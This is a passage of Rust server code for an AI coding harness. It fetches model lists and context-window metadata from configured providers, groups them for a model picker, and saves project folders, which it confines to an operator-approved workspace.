    pub modalities: ModelModalityCaps,
    /// The app's BEST ESTIMATE for the compaction budget, not a fact about the
    /// model. The model-list endpoints report `max_context_tokens: null` when no
    /// provider said anything, and the UI shows "ctx ?" there; this endpoint has no
    /// provider metadata to consult, so a number is all it can offer - consumers
    /// must treat it as an estimate and never display it as a known window.
    pub max_context_tokens: usize,
    /// The window when it is genuinely known - reported by the owning
    /// provider or matched by a family rule; `null` when unknown. Unlike
    /// `max_context_tokens` this is a fact the UI may display, so it is the
    /// one field allowed into the display cache.
    pub known_max_context_tokens: Option<usize>,
    pub experimental: bool,
}

pub async fn get_model_reasoning(
    State(state): State<AppState>,
    Query(params): Query<ModelReasoningQuery>,
) -> Json<ModelReasoningResponse> {
    let model_id = match params.model.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
        Some(m) => m,
        None => state.config.read().await.model.clone(),
    };
    // Ask the provider what it says about this model before falling back to the
    // family table. Passing `None` here meant the ONLY source of a window was the
    // table, and the table's tail was a flat 128000 - so every unrecognised model
    // was reported as 128k even where the provider knew better.
    let api_meta = live_model_metadata(&state, &model_id, params.provider_id.as_deref()).await;
    let caps = resolve_model_capabilities(&model_id, api_meta.as_ref());
    let experimental = is_google_search_model(&model_id);
    Json(ModelReasoningResponse {
        reasoning: caps.reasoning,
        modalities: caps.modalities,
        max_context_tokens: caps.max_context_tokens,
        // `resolve_model_capabilities` reports 0 for "nobody knows"; that is
        // the unknown case and must stay `null`, not a stated window.
        known_max_context_tokens: (caps.max_context_tokens > 0)
            .then_some(caps.max_context_tokens),
        experimental,
    })
}

/// The `(base, key)` pair that owns a model id's live metadata lookup.
///
/// An explicit `provider_id` names a saved custom provider's own base and
/// key, or the top-level pair when it names the active top-level provider;
/// an unknown id resolves to nothing rather than borrowing another
/// provider's credential. With no id, the active custom provider
/// (`conf.provider` pointing at a saved entry) beats the top-level base -
/// the case that used to query the wrong host with the wrong key, so a
/// custom provider's reported window never arrived.
fn live_model_provider(
    conf: &HarnessConfig,
    provider_id: Option<&str>,
) -> Option<(String, String)> {
    let pair = |base: &str, key: &str| {
        (crate::config::normalize_provider_base_url(base), key.to_string())
    };
    if let Some(pid) = provider_id.map(str::trim).filter(|s| !s.is_empty()) {
        if let Some(p) = conf.custom_providers.iter().find(|p| p.id == pid) {
            return Some(pair(&p.api_base, &p.api_key));
        }
        if pid == conf.provider || (pid == "default" && conf.provider.is_empty()) {
            return Some(pair(&conf.api_base, &conf.api_key));
        }
        return None;
    }
    if let Some(p) = conf
        .custom_providers
        .iter()
        .find(|p| !conf.provider.is_empty() && p.id == conf.provider)
    {
        return Some(pair(&p.api_base, &p.api_key));
    }
    Some(pair(&conf.api_base, &conf.api_key))
}

/// The provider's own metadata for one model id, or `None` when the provider is
/// unreachable, has no key, or does not list it.
async fn live_model_metadata(
    state: &AppState,
    model_id: &str,
    provider_id: Option<&str>,
) -> Option<serde_json::Value> {
    let conf = state.config.read().await.clone();
    let (base, api_key) = live_model_provider(&conf, provider_id)?;
    let base = base.trim().trim_end_matches('/');
    if base.is_empty() || is_google_search_model(model_id) {
        return None;
    }
    let url = if base.ends_with("/models") {
        base.to_string()
    } else {
        format!("{}/models", base)
    };
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(6))
        .build()
        .ok()?;
    let mut req = client.get(&url);
    if !api_key.is_empty() {
        // Same credential shape as the provider model fetch: Anthropic
        // takes its key in a dedicated header, everyone else bearer.
        if base.to_ascii_lowercase().contains("api.anthropic.com") {
            req = req
                .header("x-api-key", api_key)
                .header("anthropic-version", "2023-06-01");
        } else {
            req = req.header("Authorization", format!("Bearer {}", api_key));
        }
    }
    let resp = req.send().await.ok()?;
    if !resp.status().is_success() {
        return None;
    }
    let val: serde_json::Value = resp.json().await.ok()?;
    val.get("data")
        .and_then(|d| d.as_array())?
        .iter()
        .find(|item| {
            item.get("id")
                .and_then(|v| v.as_str())
                .is_some_and(|id| id.eq_ignore_ascii_case(model_id))
        })
        .cloned()
}

/// Inspect inferred (and optionally upstream-queried) capabilities for a specific model ID.
pub async fn get_model_capabilities(
    State(state): State<AppState>,
    Query(params): Query<ModelReasoningQuery>,
) -> Json<ModelCapabilities> {
    let conf = state.config.read().await.clone();
    let model_id = match params.model.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
        Some(m) => m,
        None => conf.model.clone(),
    };

    // The same owning-provider lookup as the reasoning endpoint: a second
    // top-level-only fetch here meant a custom provider's model never got
    // its own reported window on this path either.
    let api_meta =
        live_model_metadata(&state, &model_id, params.provider_id.as_deref()).await;

    Json(resolve_model_capabilities(&model_id, api_meta.as_ref()))
}

#[derive(Deserialize, Default)]
pub struct ListModelsQuery {
    pub api_base: Option<String>,
    /// Deprecated: keys in query strings leak via logs/history. Prefer POST body.
    pub api_key: Option<String>,
}

/// Body for `POST /api/models/remote` so keys never travel in a URL.
#[derive(Deserialize, Default)]
pub struct ListModelsBody {
    #[serde(default)]
    pub api_base: Option<String>,
    #[serde(default)]
    pub api_key: Option<String>,
}

fn merge_json_missing_fields(target: &mut serde_json::Value, source: &serde_json::Value) {
    let (Some(dst), Some(src)) = (target.as_object_mut(), source.as_object()) else {
        return;
    };
    for (k, v) in src {
        if v.is_null() {
            continue;
        }
        match dst.get_mut(k) {
            None | Some(serde_json::Value::Null) => {
                dst.insert(k.clone(), v.clone());
            }
            Some(existing) if existing.is_object() && v.is_object() => {
                merge_json_missing_fields(existing, v);
            }
            _ => {}
        }
    }
}

/// Extract model array items from OpenAI (`data`), LM Studio v1 (`models`), or Ollama (`models`).
fn extract_model_entries(val: &serde_json::Value) -> Option<&Vec<serde_json::Value>> {
    val.get("data")
        .and_then(|d| d.as_array())
        .or_else(|| val.get("models").and_then(|d| d.as_array()))
}

fn entry_model_id(item: &serde_json::Value) -> Option<&str> {
    item.get("id")
        .and_then(|v| v.as_str())
        .or_else(|| item.get("key").and_then(|v| v.as_str()))
        .or_else(|| item.get("name").and_then(|v| v.as_str()))
}

async fn get_json_with_auth(
    client: &reqwest::Client,
    url: &str,
    api_key: &str,
    is_anthropic: bool,
) -> Result<serde_json::Value, (Option<reqwest::StatusCode>, String)> {
    let mut req = client.get(url);
    if !api_key.is_empty() {
        if is_anthropic {
            req = req
                .header("x-api-key", api_key)
                .header("anthropic-version", "2023-06-01");
        } else {
            req = req.header("Authorization", format!("Bearer {}", api_key));
        }
    }
    let resp = req
        .send()
        .await
        .map_err(|e| (None, format!("Failed to reach {}: {}", url, e)))?;
    let status = resp.status();
    if !status.is_success() {
        let body = crate::plugins::web_fetch::read_body_capped(resp, 2048)
            .await
            .map(|(b, _)| b)
            .unwrap_or_default();
        return Err((
            Some(status),
            crate::plugins::web_search::redact_provider_error(status, &body),
        ));
    }
    resp.json::<serde_json::Value>()
        .await
        .map_err(|e| (Some(status), format!("Invalid JSON from {}: {}", url, e)))
}

async fn fetch_models_for_provider(
    provider_id: String,
    provider_name: String,
    api_base: String,
    api_key: String,
) -> Result<Vec<RemoteModelItem>, ApiError> {
    fetch_models_for_provider_with_base(provider_id, provider_name, api_base, api_key)
        .await
        .map(|(models, _)| models)
}

async fn fetch_models_for_provider_with_base(
    provider_id: String,
    provider_name: String,
    api_base: String,
    api_key: String,
) -> Result<(Vec<RemoteModelItem>, String), ApiError> {
    let normalized = crate::config::normalize_provider_base_url(&api_base);
    let base = normalized.as_str();
    if base.is_empty() {
        return Ok((Vec::new(), normalized));
    }

    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .build()
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, e.to_string()))?;
    let probe_client = reqwest::Client::builder()
        .timeout(Duration::from_secs(3))
        .build()
        .unwrap_or_else(|_| client.clone());

    let is_anthropic = base.to_ascii_lowercase().contains("api.anthropic.com");
    let origin = crate::config::provider_origin(base);
    let has_version_path = {
        let lb = base.to_ascii_lowercase();
        lb.ends_with("/v1")
            || lb.ends_with("/v1beta/openai")
            || lb.contains("/api/v")
            || lb.ends_with("/models")
    };

    // Candidate URLs: if the user entered bare `ip:port` without `/v1`, try
    // `{base}/v1/models` and native LM Studio/Ollama endpoints automatically.
    let mut candidates: Vec<(String, String)> = Vec::new();
    if base.ends_with("/models") {
        let clean = base.trim_end_matches("/models").trim_end_matches('/').to_string();
        candidates.push((base.to_string(), clean));
    } else if has_version_path {
        candidates.push((format!("{}/models", base), base.to_string()));
    } else {
        candidates.push((format!("{}/v1/models", base), format!("{}/v1", base)));
        candidates.push((format!("{}/models", base), base.to_string()));
        if let Some(ref orig) = origin {
            candidates.push((format!("{}/api/v0/models", orig), format!("{}/v1", orig)));
            candidates.push((format!("{}/api/v1/models", orig), format!("{}/v1", orig)));
            candidates.push((format!("{}/api/tags", orig), format!("{}/v1", orig)));
        }
    }

    let mut discovered_base = normalized.clone();
    let mut raw_entries: Option<Vec<serde_json::Value>> = None;
    let mut last_err: Option<(Option<reqwest::StatusCode>, String)> = None;

    for (url, candidate_base) in &candidates {
        match get_json_with_auth(&client, url, &api_key, is_anthropic).await {
            Ok(val) => {
                if let Some(entries) = extract_model_entries(&val) {
                    raw_entries = Some(entries.clone());
                    discovered_base = candidate_base.clone();
                    break;
                }
                last_err = Some((
                    None,
                    format!("{} returned no model list (unexpected response shape)", provider_name),
                ));
            }
            Err((status, msg)) => {
                // Auth failures are authoritative on the first matching endpoint.
                let is_auth = matches!(
                    status,
                    Some(reqwest::StatusCode::UNAUTHORIZED) | Some(reqwest::StatusCode::FORBIDDEN)
                );
                last_err = Some((status, msg));
                if is_auth {
                    break;
                }
            }
        }
    }

    let mut entries = match raw_entries {
        Some(e) => e,
        None => {
            let msg = last_err
                .map(|(_, m)| m)
                .unwrap_or_else(|| format!("Failed to reach {}", provider_name));
            return Err(ApiError::from((
                StatusCode::BAD_GATEWAY,
                format!("{} rejected the request: {}", provider_name, msg),
            )));
        }
    };

    // Enrich missing `max_context_tokens` or `kind == Unknown` from native
    // LM Studio / Ollama REST APIs (ZERO guessing — only real API metadata).
    let needs_enrichment = entries.iter().any(|item| {
        let Some(id) = entry_model_id(item) else {
            return false;
        };
        crate::models::capabilities::infer_known_model_context_window(id, Some(item)).is_none()
            || classify_model_kind(id, Some(item)) == crate::models::capabilities::ModelKind::Unknown
    });

    if needs_enrichment && !is_anthropic {
        if let Some(ref orig) = origin {
            let mut extra_by_id: std::collections::HashMap<String, serde_json::Value> =
                std::collections::HashMap::new();

            // 1. LM Studio native REST API v0 (`/api/v0/models`) and v1 (`/api/v1/models`).
            for native_url in [
                format!("{}/api/v0/models", orig),
                format!("{}/api/v1/models", orig),
            ] {
                if let Ok(val) = get_json_with_auth(&probe_client, &native_url, &api_key, false).await {
                    if let Some(arr) = extract_model_entries(&val) {
                        for m in arr {
                            if let Some(id) = entry_model_id(m) {
                                let target = extra_by_id
                                    .entry(id.to_string())
                                    .or_insert_with(|| serde_json::Value::Object(serde_json::Map::new()));
                                merge_json_missing_fields(target, m);
                            }
                        }
                    }
                }
            }

            // Merge any LM Studio native metadata we found.
            for item in &mut entries {
                if let Some(id) = entry_model_id(item).map(|s| s.to_string()) {
                    if let Some(extra) = extra_by_id.get(&id) {
                        merge_json_missing_fields(item, extra);
                    }
                }
            }

            // 2. Ollama `/api/show` for models still missing ctx or kind.
            let still_missing: Vec<String> = entries
                .iter()
                .filter_map(|item| {
                    let id = entry_model_id(item)?;
                    let missing_ctx = crate::models::capabilities::infer_known_model_context_window(
                        id,
                        Some(item),
                    )
                    .is_none();
                    let missing_kind = classify_model_kind(id, Some(item))
                        == crate::models::capabilities::ModelKind::Unknown;
                    (missing_ctx || missing_kind).then(|| id.to_string())
                })
                .take(20)
                .collect();

            if !still_missing.is_empty() {
                let show_url = format!("{}/api/show", orig);
                // Quick check on the first model to see if this host speaks Ollama.
                let first_id = &still_missing[0];
                let mut first_req = probe_client
                    .post(&show_url)
                    .json(&serde_json::json!({ "model": first_id }));
                if !api_key.is_empty() {
                    first_req = first_req.header("Authorization", format!("Bearer {}", api_key));
                }
                if let Ok(resp) = first_req.send().await {
                    if resp.status().is_success() {
                        let mut ollama_info: std::collections::HashMap<String, serde_json::Value> =
                            std::collections::HashMap::new();
                        if let Ok(val) = resp.json::<serde_json::Value>().await {
                            ollama_info.insert(first_id.clone(), val);
                        }
                        let mut handles = Vec::new();
                        for mid in still_missing.into_iter().skip(1) {
                            let c = probe_client.clone();
                            let u = show_url.clone();
                            let k = api_key.clone();
                            handles.push(tokio::spawn(async move {
                                let mut r = c.post(&u).json(&serde_json::json!({ "model": mid }));
                                if !k.is_empty() {
                                    r = r.header("Authorization", format!("Bearer {}", k));
                                }
                                let resp = r.send().await.ok()?;
                                if !resp.status().is_success() {
                                    return None;
                                }
                                let v = resp.json::<serde_json::Value>().await.ok()?;
                                Some((mid, v))
                            }));
                        }
                        for h in handles {
                            if let Ok(Some((mid, v))) = h.await {
                                ollama_info.insert(mid, v);
                            }
                        }
                        for item in &mut entries {
                            let Some(id) = entry_model_id(item).map(|s| s.to_string()) else {
                                continue;
                            };
                            let Some(info) = ollama_info.get(&id) else {
                                continue;
                            };
                            // Flatten `model_info["<arch>.context_length"]` into `metadata.context_length`
                            // so the existing extractor picks up the exact reported value.
                            let mut patch = serde_json::Map::new();
                            if let Some(caps) = info.get("capabilities") {
                                patch.insert("capabilities".to_string(), caps.clone());
                            }
                            if let Some(mi) = info.get("model_info").and_then(|m| m.as_object()) {
                                let mut meta = serde_json::Map::new();
                                for (k, v) in mi {
                                    if k.ends_with(".context_length") {
                                        meta.insert("context_length".to_string(), v.clone());
                                        break;
                                    }
                                }
                                if !meta.is_empty() {
                                    patch.insert("metadata".to_string(), serde_json::Value::Object(meta));
                                }
                            }
                            if !patch.is_empty() {
                                merge_json_missing_fields(item, &serde_json::Value::Object(patch));
                            }
                        }
                    }
                }
            }
        }
    }

    let mut list = Vec::new();
    for item in &entries {
        if let Some(id) = entry_model_id(item) {
            let owned_by = item
                .get("owned_by")
                .or_else(|| item.get("publisher"))
                .and_then(|o| o.as_str())
                .map(|s| s.to_string());
            let caps = resolve_model_capabilities(id, Some(item));
            list.push(RemoteModelItem {
                id: id.to_string(),
                owned_by,
                provider_id: provider_id.clone(),
                provider_name: provider_name.clone(),
                reasoning: caps.reasoning,
                modalities: caps.modalities,
                kind: classify_model_kind(id, Some(item)),
                // Strictly what the API reported (including LM Studio / Ollama
                // native endpoints). Never guessed from model family.
                max_context_tokens: crate::models::capabilities::infer_known_model_context_window(
                    id,
                    Some(item),
                ),
                experimental: is_google_search_model(id),
            });
        }
    }
    Ok((list, discovered_base))
}

pub async fn list_remote_models(
    State(state): State<AppState>,
    Query(params): Query<ListModelsQuery>,
) -> Result<Json<Vec<RemoteModelItem>>, ApiError> {
    resolve_models(state, params.api_base, params.api_key).await
}

/// `POST /api/models/remote` â€” same as GET but accepts `{api_base, api_key}` in
/// the body so credentials never appear in URLs, logs, or browser history.
pub async fn list_remote_models_post(
    State(state): State<AppState>,
    Json(body): Json<ListModelsBody>,
) -> Result<Json<Vec<RemoteModelItem>>, ApiError> {
    resolve_models(state, body.api_base, body.api_key).await
}

async fn resolve_models(
    state: AppState,
    api_base: Option<String>,
    api_key: Option<String>,
) -> Result<Json<Vec<RemoteModelItem>>, ApiError> {
    let conf = state.config.read().await.clone();
    let api_base = api_base
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| conf.api_base.clone());
    let base_norm = api_base.trim().trim_end_matches('/').to_string();

    // Match the requested base to a configured provider. Its key is the only key
    // that may be used: falling back to the *active* provider's key silently sent
    // one provider's credential to another provider's host (and caused 401s).
    let matched = conf
        .custom_providers
        .iter()
        .find(|p| p.api_base.trim_end_matches('/') == base_norm);

    let (pid, pname, stored_key) = match matched {
        Some(p) => (p.id.clone(), p.name.clone(), p.api_key.clone()),
        None if base_norm == conf.api_base.trim().trim_end_matches('/') => (
            conf.provider.clone(),
            if conf.provider.is_empty() { "provider".to_string() } else { conf.provider.clone() },
            conf.api_key.clone(),
        ),
        None => (
            String::new(),
            base_norm
                .trim_start_matches("https://")
                .trim_start_matches("http://")
                .split('/')
                .next()
                .unwrap_or("provider")
                .to_string(),
            String::new(),
        ),
    };

    // A redacted placeholder (or empty value) means "use the stored key for THIS
    // provider"; never borrow a different provider's credential.
    let api_key = api_key
        .filter(|k| !k.is_empty() && k != crate::secret_redaction::SECRET_REDACTED)
        .unwrap_or(stored_key);

    if base_norm.is_empty() {
        return Ok(Json(built_in_experimental_models()));
    }

    let mut list = fetch_models_for_provider(pid, pname, api_base, api_key).await?;

    list.sort_by(|a, b| a.id.cmp(&b.id));
    Ok(Json(list))
}

#[derive(Serialize)]
pub struct ProviderModelsGroup {
    pub provider_id: String,
    pub provider_name: String,
    pub is_active: bool,
    pub has_credentials: bool,
    pub error: Option<String>,
    pub models: Vec<RemoteModelItem>,
}

pub async fn list_all_provider_models(
    State(state): State<AppState>,
) -> Json<Vec<ProviderModelsGroup>> {
    let conf = state.config.read().await.clone();
    let mut futs = Vec::new();

    for p in conf.custom_providers.iter().filter(|p| p.enabled) {
        // API keys are optional, so a keyless provider is still probed live:
        // the request simply goes out without an Authorization header. It must
        // not be mislabelled "No Key" and hidden from the model picker.
        let has_cred = !p.api_key.trim().is_empty()
            || crate::config::is_local_provider_endpoint(&p.api_base);
        let p_clone = p.clone();
        let is_act = p.is_active || p.id == conf.provider;
        futs.push(async move {
            if p_clone.api_base.trim().is_empty() {
                let mut fallback = Vec::new();
                if !p_clone.default_model.trim().is_empty() {
                    let caps = resolve_model_capabilities(&p_clone.default_model, None);
                    fallback.push(RemoteModelItem {
                        id: p_clone.default_model.clone(),
                        owned_by: Some(p_clone.id.clone()),
                        provider_id: p_clone.id.clone(),
                        provider_name: p_clone.name.clone(),
                        reasoning: caps.reasoning,
                        modalities: caps.modalities,
                        kind: classify_model_kind(&p_clone.default_model, None),
                        // Synthesised from the provider's configured model: no
                        // window was reported, but a family rule that knows
                        // this id is still stated, like the live fetch path.
                        max_context_tokens: infer_known_model_context_window(
                            &p_clone.default_model,
                            None,
                        ),
                        experimental: is_google_search_model(&p_clone.default_model),
                    });
                }
                return ProviderModelsGroup {
                    provider_id: p_clone.id,
                    provider_name: p_clone.name,
                    is_active: is_act,
                    has_credentials: has_cred,
                    error: None,
                    models: fallback,
                };
            }

            match fetch_models_for_provider(
                p_clone.id.clone(),
                p_clone.name.clone(),
                p_clone.api_base.clone(),
                p_clone.api_key.clone(),
            )
            .await
            {
                Ok(mut models) => {
                    models.sort_by(|a, b| a.id.cmp(&b.id));
                    ProviderModelsGroup {
                        provider_id: p_clone.id,
                        provider_name: p_clone.name,
                        is_active: is_act,
                        // A successful live fetch proves the endpoint works,
                        // whether or not a key was supplied: a keyless remote
                        // provider must not be labelled "No Key".
                        has_credentials: true,
                        error: None,
                        models,
                    }
                }
                Err(e) => {
                    let err_msg = e.message;
                    let is_auth = err_msg.contains("401")
                        || err_msg.contains("403")
                        || err_msg.to_ascii_lowercase().contains("unauthorized")
                        || err_msg.to_ascii_lowercase().contains("invalid api key");
                    let mut fallback = Vec::new();
                    if !p_clone.default_model.trim().is_empty() {
                        let caps = resolve_model_capabilities(&p_clone.default_model, None);
                        fallback.push(RemoteModelItem {
                            id: p_clone.default_model.clone(),
                            owned_by: Some(p_clone.id.clone()),
                            provider_id: p_clone.id.clone(),
                            provider_name: p_clone.name.clone(),
                            reasoning: caps.reasoning,
                            modalities: caps.modalities,
                            kind: classify_model_kind(&p_clone.default_model, None),
                            max_context_tokens: infer_known_model_context_window(
                                &p_clone.default_model,
                                None,
                            ),
                            experimental: is_google_search_model(&p_clone.default_model),
                        });
                    }
                    ProviderModelsGroup {
                        provider_id: p_clone.id,
                        provider_name: p_clone.name,
                        is_active: is_act,
                        has_credentials: has_cred,
                        error: Some(if is_auth {
                            format!(
                                "{} (check the API key in Settings \u{2192} Providers; a rejected key is a soft error you can fix without restarting)",
                                err_msg
                            )
                        } else {
                            err_msg
                        }),
                        models: fallback,
                    }
                }
            }
        });
    }

    let mut groups = futures_util::future::join_all(futs).await;
    // The single top-level provider counts too: a harness pointed at
    // `https://host/v1` with an `api_key` + `model` (no saved custom provider)
    // is a working setup, and the model picker must show it as one.
    let top_base = conf.api_base.trim();
    if !top_base.is_empty() && crate::config::has_usable_provider(&conf) {
        let provider_id = if conf.provider.trim().is_empty() {
            "default".to_string()
        } else {
            conf.provider.clone()
        };
        // Activating a saved custom provider sets `conf.provider` to ITS id, so
        // this block used to append a second group carrying the same
        // `provider_id` as the one the loop above already produced - and the
        // picker, which groups by that id, rendered the provider twice with its
        // active model listed under both (round-17 P2-2). A custom provider
        // that already speaks for this id wins; the top-level group only
        // appears when no saved provider covers it. The built-in group is
        // appended first so this early return cannot drop it.
        if groups.iter().any(|g| g.provider_id == provider_id) {
            groups.push(builtin_group());
            return Json(groups);
        }
        let mut models: Vec<RemoteModelItem> = Vec::new();
        if !conf.model.trim().is_empty() {
            let caps = resolve_model_capabilities(&conf.model, None);
            models.push(RemoteModelItem {
                id: conf.model.clone(),
                owned_by: Some(provider_id.clone()),
                provider_id: provider_id.clone(),
                provider_name: if provider_id == "default" {
                    "Default Provider".to_string()
                } else {
                    provider_id.clone()
                },
                reasoning: caps.reasoning,
                modalities: caps.modalities,
                kind: classify_model_kind(&conf.model, None),
                max_context_tokens: infer_known_model_context_window(&conf.model, None),
                experimental: is_google_search_model(&conf.model),
            });
        }
        if models.is_empty() {
            models = fetch_models_for_provider(
                provider_id.clone(),
                "Default Provider".to_string(),
                top_base.to_string(),
                conf.api_key.clone(),
            )
            .await
            .unwrap_or_default();
        }
        groups.push(ProviderModelsGroup {
            provider_id: provider_id.clone(),
            provider_name: if provider_id == "default" {
                "Default Provider".to_string()
            } else {
                provider_id.clone()
            },
            is_active: provider_id == conf.provider,
            has_credentials: true,
            error: None,
            models,
        });
    }
    groups.push(builtin_group());

    Json(groups)
}

/// The trailing "Built-in Experimental" group, built in one place so the early
/// return above and the fall-through below cannot drift apart.
fn builtin_group() -> ProviderModelsGroup {
    ProviderModelsGroup {
        provider_id: "builtin".to_string(),
        provider_name: "Built-in Experimental".to_string(),
        is_active: false,
        has_credentials: true,
        error: None,
        models: built_in_experimental_models(),
    }
}

#[derive(Serialize)]
pub struct ProjectSummary {
    pub id: String,
    pub name: String,
    pub path: String,
    pub icon: String,
    pub is_active: bool,
    pub session_count: usize,
    pub defaults: crate::config::ProjectDefaults,
    /// Additional folders in this project (primary `path` excluded).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub extra_paths: Vec<String>,
}

pub async fn list_projects(State(state): State<AppState>) -> Json<Vec<ProjectSummary>> {
    let conf = state.config.read().await;
    let sessions = state.sessions.read().await;

    let mut list = Vec::new();
    for p in &conf.projects {
        let count = sessions.values().filter(|s| s.project_id == p.id).count();
        list.push(ProjectSummary {
            id: p.id.clone(),
            name: p.name.clone(),
            path: p.path.display().to_string(),
            icon: p.icon.clone(),
            is_active: p.id == conf.active_project_id,
            session_count: count,
            defaults: {
                let mut defaults = p.defaults.clone();
                // The Discord webhook is a credential: answer it masked,
                // exactly like GET /api/config does.
                defaults.redact_secrets();
                defaults
            },
            extra_paths: p
                .extra_paths
                .iter()
                .map(|f| f.display().to_string())
                .collect(),
        });
    }
    Json(list)
}

fn json_api_error(status: StatusCode, message: impl Into<String>) -> (StatusCode, Json<serde_json::Value>) {
    (status, Json(serde_json::json!({ "error": message.into() })))
}

fn normalize_display_path(p: &std::path::Path) -> String {
    let raw = p.display().to_string();
    let stripped = if let Some(rest) = raw.strip_prefix(r"\\?\UNC\") {
        format!(r"\\{}", rest)
    } else if let Some(rest) = raw.strip_prefix(r"\\?\") {
        rest.to_string()
    } else {
        raw
    };
    // Ensure bare Windows drive letter like "C:" becomes "C:\"
    if stripped.len() == 2 && stripped.as_bytes()[1] == b':' && stripped.as_bytes()[0].is_ascii_alphabetic() {
        format!("{}\\", stripped)
    } else {
        stripped
    }
}

#[derive(Deserialize)]
pub struct SaveProjectRequest {
    pub id: Option<String>,
    pub name: String,
    pub path: String,
    pub icon: Option<String>,
    pub set_active: Option<bool>,
    #[serde(default)]
    pub defaults: Option<crate::config::ProjectDefaults>,
    /// Additional workspace folders to attach to this project.
    #[serde(default)]
    pub extra_paths: Vec<String>,
}

/// Resolve a caller-supplied project folder to a canonical path, confined to the
/// operator's floor.
///
/// Every project folder - the primary path and every extra path - goes through
/// here, because these were the one way to widen the sandbox floor: the check
/// runs BEFORE the `create_dir_all`, since making a directory outside the
/// workspace is already a write outside it.
async fn resolve_project_folder(
    state: &AppState,
    raw: &str,
    grandfathered: &[PathBuf],
) -> Result<PathBuf, (StatusCode, Json<serde_json::Value>)> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(json_api_error(
            StatusCode::BAD_REQUEST,
            "Path cannot be empty.",
        ));
    }
    // Normalize a bare drive letter, e.g. "D:" -> "D:\"
    let p = if trimmed.len() == 2
        && trimmed.as_bytes()[1] == b':'
        && trimmed.as_bytes()[0].is_ascii_alphabetic()
    {
        std::path::PathBuf::from(format!("{}\\", trimmed))
    } else {
        std::path::PathBuf::from(trimmed)
    };
    let resolved = if p.is_absolute() {
        p
    } else {
        std::env::current_dir()
            .unwrap_or_else(|_| std::path::PathBuf::from("."))
            .join(p)
    };
    if resolved.is_file() {
        return Err(json_api_error(
            StatusCode::BAD_REQUEST,
            format!("'{}' is a file, not a directory.", resolved.display()),
        ));
    }
    let norm = tokio::fs::canonicalize(&resolved)
        .await
        .map(|p| std::path::PathBuf::from(normalize_display_path(&p)))
        .unwrap_or_else(|_| std::path::PathBuf::from(normalize_display_path(&resolved)));
    // A folder the operator already granted stays granted. The comparison is on the
    // CANONICAL target where one can still be resolved, so a reparse point (or any
    // other spelling) cannot impersonate a granted folder: round-11 LOW-3 matched
    // the raw input string instead, which re-granted a path the caller had deleted
    // and re-created, and would let a different spelling of an out-of-floor directory
    // slip through. When the folder no longer exists the raw spelling is the only
    // thing left to compare, so that stays as the fallback.
    let already_granted = grandfathered.iter().any(|g| g == &norm)
        || grandfathered.iter().any(|g| {
            std::fs::canonicalize(g)
                .map(|c| c == resolved || c == norm)
                .unwrap_or(false)
        });
    if already_granted {
        return Ok(norm);
    }
    // A reparse point is never a NEW grant: the directory it points at can be
    // re-aimed afterwards, which is exactly how round-11 CRITICAL-1 escaped.
    //
    // Both spellings are checked. The stored grant and every later root
    // computation use the CANONICAL target, so a guard that only looks at the
    // pre-canonical input can be steered by presenting a different spelling that
    // is not itself a link but resolves to one - round-11 architecture finding #5.
    if is_reparse_point(&resolved) || is_reparse_point(&norm) {
        return Err(json_api_error(
            StatusCode::FORBIDDEN,
            format!(
                "Refusing to use '{}': a link or junction cannot be a project folder.",
                resolved.display()
            ),
        ));
    }
    ensure_within_operator_floor(state, &resolved, grandfathered).await?;
    if let Err(e) = tokio::fs::create_dir_all(&resolved).await {
        return Err(json_api_error(
            StatusCode::BAD_REQUEST,
            format!(
                "Failed to create project folder '{}': {}",
                resolved.display(),
                e
            ),
        ));
    }
    Ok(norm)
}

pub async fn save_project(
    State(state): State<AppState>,
    Json(payload): Json<SaveProjectRequest>,
) -> Result<Json<ProjectSummary>, (StatusCode, Json<serde_json::Value>)> {
    let clean_name = payload.name.trim().to_string();
    if clean_name.is_empty() {
        return Err(json_api_error(StatusCode::BAD_REQUEST, "Project name cannot be empty."));
    }
    let trimmed_path = payload.path.trim();
    if trimmed_path.is_empty() {
        return Err(json_api_error(StatusCode::BAD_REQUEST, "Project workspace path cannot be empty."));
    }

    // The id is resolved BEFORE the path: updating an existing project may write
    // back the folder it already owns, and that folder has to be known here so
    // `ensure_within_operator_floor` can treat it as already granted.
    let id = {
        let conf = state.config.write().await;
        match payload.id.filter(|s| !s.trim().is_empty()) {
            Some(explicit_id) => {
                // Reject reserved ids (e.g. `__conversations__`) and blank ids.
                validate_explicit_project_id(&explicit_id)
                    .map_err(|(code, msg)| json_api_error(code, msg))?;
                explicit_id
            }
            None => {
                let base_slug: String = clean_name
                    .to_lowercase()
                    .chars()
                    .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
                    .collect::<String>()
                    .split('-')
                    .filter(|s| !s.is_empty())
                    .collect::<Vec<_>>()
                    .join("-");
                let seed = if base_slug.is_empty() {
                    format!("proj_{}", chrono::Utc::now().timestamp_millis())
                } else {
                    base_slug
                };
                let mut candidate = seed.clone();
                let mut suffix = 2usize;
                while conf.projects.iter().any(|p| p.id == candidate)
                    || candidate == crate::config::CONVERSATIONS_PROJECT_ID
                {
                    candidate = format!("{}-{}", seed, suffix);
                    suffix += 1;
                }
                candidate
            }
        }
    };
    let grandfathered: Vec<PathBuf> = {
        let conf = state.config.read().await;
        conf.projects
            .iter()
            .find(|p| p.id == id)
            .map(|p| vec![p.path.clone()])
            .unwrap_or_default()
    };
    // One confined entry point for every project folder, primary or extra. The
    // floor check runs BEFORE anything is created: a `create_dir_all` outside the
    // floor is already a write outside the workspace.
    let path_buf = resolve_project_folder(&state, trimmed_path, &grandfathered).await?;
    let final_path_str = normalize_display_path(&path_buf);

    let icon = payload.icon.filter(|s| !s.trim().is_empty()).unwrap_or_else(|| "\u{1F4C1}".to_string());
    let set_active = payload.set_active.unwrap_or(true);

    // Resolve and validate additional folders (created if missing). Each one goes
    // through the same confined resolver as the primary path: `extra_paths` was
    // the identical widening trick.
    let mut extra_paths: Vec<std::path::PathBuf> = Vec::new();
    for raw in &payload.extra_paths {
        if raw.trim().is_empty() {
            continue;
        }
        let resolved = resolve_project_folder(&state, raw, &grandfathered).await?;
        if resolved != path_buf && !extra_paths.iter().any(|existing| existing == &resolved) {
            extra_paths.push(resolved);
        }
    }

